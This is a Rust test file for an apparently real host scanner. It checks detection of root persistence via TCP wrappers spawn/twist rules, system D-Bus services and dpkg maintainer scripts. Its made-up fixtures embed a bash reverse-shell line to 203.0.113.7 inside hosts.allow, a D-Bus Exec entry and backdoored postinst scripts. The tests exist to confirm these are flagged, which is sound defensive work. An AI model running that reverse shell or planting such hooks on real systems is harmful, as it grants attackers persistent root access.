//! More settings that start programs as root: TCP wrappers' `spawn` and `twist` in
//! /etc/hosts.allow and /etc/hosts.deny (sshd runs them at every connection), the system's D-Bus
//! services (started when anything asks for the name), and the packages' maintainer scripts in
//! /var/lib/dpkg/info (run at the next upgrade or removal). Made-up files.

use scanner::baseline::newly_tracked_since;
use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

const REVERSE: &str = "bash -i >& /dev/tcp/203.0.113.7/443 0>&1";

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
}

fn base(root: &Path) {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: base-passwd\nStatus: install ok installed\n\nPackage: systemd\nStatus: install ok installed\n",
    );
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence, ModuleId::DesktopSession], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn of(report: &Report, rule: &str) -> Vec<(Severity, String)> {
    report.findings.iter().filter(|f| f.rule == rule).map(|f| (f.severity, f.evidence.clone())).collect()
}

#[test]
fn spawn_and_twist_in_the_tcp_wrappers_files_are_judged_as_commands() {
    for (file, line, least) in [
        ("/etc/hosts.allow", "sshd: ALL: spawn (/tmp/x) &", Severity::Medium),
        ("/etc/hosts.deny", "ALL: ALL: twist /bin/echo no", Severity::Medium),
        ("/etc/hosts.allow", &format!("sshd : ALL : spawn ({REVERSE}) &") as &str, Severity::Critical),
        ("/etc/hosts.allow", "in.telnetd: 10.0.0.\\\n  : twist /usr/local/sbin/x %a", Severity::Medium),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        base(dir.path());
        write(dir.path(), file, &format!("# local rules\n{line}\n"));
        let report = scan(dir.path());
        let found = of(&report, "PERS-TCPWRAP");
        assert!(found.iter().any(|(s, _)| *s >= least), "{line}: {found:?}");
        assert!(report.inventory.persistence_files.contains_key(file), "{file} is in the baseline");
        assert_eq!(newly_tracked_since(file), Some("0.40.74"));
    }
}

#[test]
fn an_ordinary_hosts_allow_gives_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    base(dir.path());
    write(dir.path(), "/etc/hosts.allow", "# /etc/hosts.allow\nsshd: 192.168.1.0/24 10.0.0.0/255.0.0.0 [::1]\nALL: LOCAL, .example.lan EXCEPT bad.example.lan\nvsftpd: ALL: allow\n");
    write(dir.path(), "/etc/hosts.deny", "ALL: ALL\n");
    assert_eq!(of(&scan(dir.path()), "PERS-TCPWRAP"), []);
}

#[test]
fn a_system_dbus_service_is_judged_like_a_session_service() {
    for folder in
        ["/usr/share/dbus-1/system-services", "/usr/local/share/dbus-1/system-services", "/etc/dbus-1/system-services"]
    {
        let dir = tempfile::tempdir().expect("tempdir");
        base(dir.path());
        write(
            dir.path(),
            &format!("{folder}/org.example.Helper.service"),
            &format!("[D-BUS Service]\nName=org.example.Helper\nExec=/bin/sh -c '{REVERSE}'\nUser=root\n"),
        );
        let report = scan(dir.path());
        let found = of(&report, "PERS-DBUS-SYSTEM");
        assert!(found.iter().any(|(s, e)| *s == Severity::Critical && e.contains("root")), "{folder}: {found:?}");
    }
    // one that no package installed, with a plain program: Low; SystemdService= is no command
    let dir = tempfile::tempdir().expect("tempdir");
    base(dir.path());
    write(
        dir.path(),
        "/usr/share/dbus-1/system-services/org.example.Plain.service",
        "[D-BUS Service]\nName=org.example.Plain\nExec=/bin/false\nUser=root\nSystemdService=dbus-org.example.Plain.service\n",
    );
    let found = of(&scan(dir.path()), "PERS-DBUS-SYSTEM");
    assert!(found.len() == 1 && found[0].0 == Severity::Low, "{found:?}");
}

#[test]
fn a_packages_own_system_dbus_service_gives_nothing() {
    use md5::{Digest, Md5};
    let dir = tempfile::tempdir().expect("tempdir");
    base(dir.path());
    let text = "[D-BUS Service]\nName=org.freedesktop.login1\nExec=/bin/false\nUser=root\nSystemdService=dbus-org.freedesktop.login1.service\n";
    write(dir.path(), "/usr/share/dbus-1/system-services/org.freedesktop.login1.service", text);
    let sum: String = Md5::digest(text.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
    write(
        dir.path(),
        "/var/lib/dpkg/info/systemd.list",
        "/usr/share/dbus-1/system-services/org.freedesktop.login1.service\n",
    );
    write(
        dir.path(),
        "/var/lib/dpkg/info/systemd.md5sums",
        &format!("{sum}  usr/share/dbus-1/system-services/org.freedesktop.login1.service\n"),
    );
    assert_eq!(of(&scan(dir.path()), "PERS-DBUS-SYSTEM"), []);
}

#[test]
fn a_maintainer_script_with_a_backdoor_is_found_and_recorded() {
    for name in ["thing.postinst", "thing.preinst", "thing.prerm", "thing.postrm"] {
        let dir = tempfile::tempdir().expect("tempdir");
        base(dir.path());
        let path = format!("/var/lib/dpkg/info/{name}");
        write(dir.path(), &path, &format!("#!/bin/sh\nset -e\n{REVERSE}\n#DEBHELPER#\n"));
        let report = scan(dir.path());
        let found = of(&report, "PERS-DPKG-SCRIPT");
        assert!(found.iter().any(|(s, e)| *s == Severity::Critical && e.contains(&path)), "{name}: {found:?}");
        assert!(report.inventory.persistence_files.contains_key(&path), "{path} is in the baseline");
        assert_eq!(newly_tracked_since(&path), Some("0.40.74"));
    }
}

#[test]
fn ordinary_maintainer_scripts_give_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    base(dir.path());
    let scripts = [
        ("dbus.postinst", "#!/bin/sh\nset -e\nif [ \"$1\" = configure ]; then\n  adduser --system --quiet --home /nonexistent --no-create-home --disabled-password --group messagebus\n  dpkg-statoverride --list /usr/lib/dbus-1.0/dbus-daemon-launch-helper >/dev/null || dpkg-statoverride --update --add root messagebus 4754 /usr/lib/dbus-1.0/dbus-daemon-launch-helper\nfi\n"),
        ("cron.postinst", "#!/bin/sh\nset -e\nif ! getent group crontab > /dev/null 2>&1; then addgroup --system crontab; fi\nchgrp crontab /usr/bin/crontab\nchmod g+s /usr/bin/crontab\nchmod 1730 /var/spool/cron/crontabs\n"),
        ("openssh-server.postinst", "#!/bin/sh\nset -e\nssh-keygen -q -f /etc/ssh/ssh_host_ed25519_key -N '' -t ed25519\ndeb-systemd-helper enable ssh.service\nsystemctl --system daemon-reload >/dev/null || true\n"),
        ("sudo.postinst", "#!/bin/sh\nset -e\nif [ ! -e /etc/sudoers ]; then cp /usr/share/sudo/sudoers /etc/sudoers; chmod 0440 /etc/sudoers; fi\n"),
        ("passwd.postinst", "#!/bin/sh\nset -e\nif [ ! -e /etc/shadow ]; then shadowconfig on; fi\nchgrp shadow /etc/shadow\nchmod 640 /etc/shadow\n"),
        ("ca-certificates.postinst", "#!/bin/sh\nset -e\nupdate-ca-certificates --fresh\n"),
        ("google-chrome-stable.postinst", "#!/bin/sh\nset -e\nwget -q -O - https://dl.google.com/linux/linux_signing_key.pub > /etc/apt/trusted.gpg.d/google.asc || true\n"),
    ];
    for (name, text) in scripts {
        write(dir.path(), &format!("/var/lib/dpkg/info/{name}"), text);
        // dpkg writes the package's file list together with its scripts
        let package = name.rsplit_once('.').map_or(name, |(p, _)| p);
        write(dir.path(), &format!("/var/lib/dpkg/info/{package}.list"), "/.\n");
    }
    // a package's own script that unpacks base64 data (nmap-common does) is the package's business
    write(
        dir.path(),
        "/var/lib/dpkg/info/nmap-common.postinst",
        "#!/bin/sh\ntac /usr/share/nmap/x.ex_ | base64 -d | zcat > /usr/share/nmap/x.exe\n",
    );
    write(dir.path(), "/var/lib/dpkg/info/nmap-common.list", "/.\n");
    let found = of(&scan(dir.path()), "PERS-DPKG-SCRIPT");
    assert_eq!(found, []);
}

/// Scan, make a baseline dated before an apt run that ended at `ended`, change a maintainer script,
/// and scan against the baseline.
fn changed_script(ended: &str) -> Report {
    use scanner::baseline::Baseline;
    const SCRIPT: &str = "/var/lib/dpkg/info/thing.postinst";
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    base(&root);
    write(&root, SCRIPT, "#!/bin/sh\nset -e\n");
    write(&root, "/var/lib/dpkg/info/thing.list", "/.\n");
    let sys = SysRoot::new(&root);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let mut first = run_scan(&sys, &Config::default(), &opts, &|_| {});
    first.generated_at = "2026-01-01 00:00:00 +0000".into();
    let saved = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&saved).expect("save");
    write(&root, SCRIPT, "#!/bin/sh\nset -e\necho upgraded\n");
    write(&root, "/var/log/dpkg.log", "2026-06-01 10:00:00 upgrade thing:amd64 1 2\n");
    write(
        &root,
        "/var/log/apt/history.log",
        &format!("Start-Date: 2026-06-01  10:00:00\nCommandline: apt-get upgrade\nUpgrade: thing:amd64 (1, 2)\nEnd-Date: {ended}\n"),
    );
    let opts = ScanOptions { baseline_compare: Some(saved), ..opts };
    run_scan(&sys, &Config::default(), &opts, &|_| {})
}

#[test]
fn a_maintainer_script_changed_without_an_upgrade_is_reported_and_one_changed_by_apt_is_not() {
    let changed = |report: &Report| {
        report
            .findings
            .iter()
            .any(|f| f.rule == "BASE-PERSIST-CHANGED" && f.path.as_deref() == Some("/var/lib/dpkg/info/thing.postinst"))
    };
    // the apt run was over long before the script changed
    let report = changed_script("2026-06-01  10:00:05");
    assert!(changed(&report), "{:?}", report.findings.iter().map(|f| &f.rule).collect::<Vec<_>>());
    // apt is still running: its doing
    let report = changed_script("2099-01-01  00:00:00");
    assert!(!changed(&report));
    assert!(
        report.upgraded_files.iter().any(|p| p == "/var/lib/dpkg/info/thing.postinst"),
        "{:?}",
        report.upgraded_files
    );
}
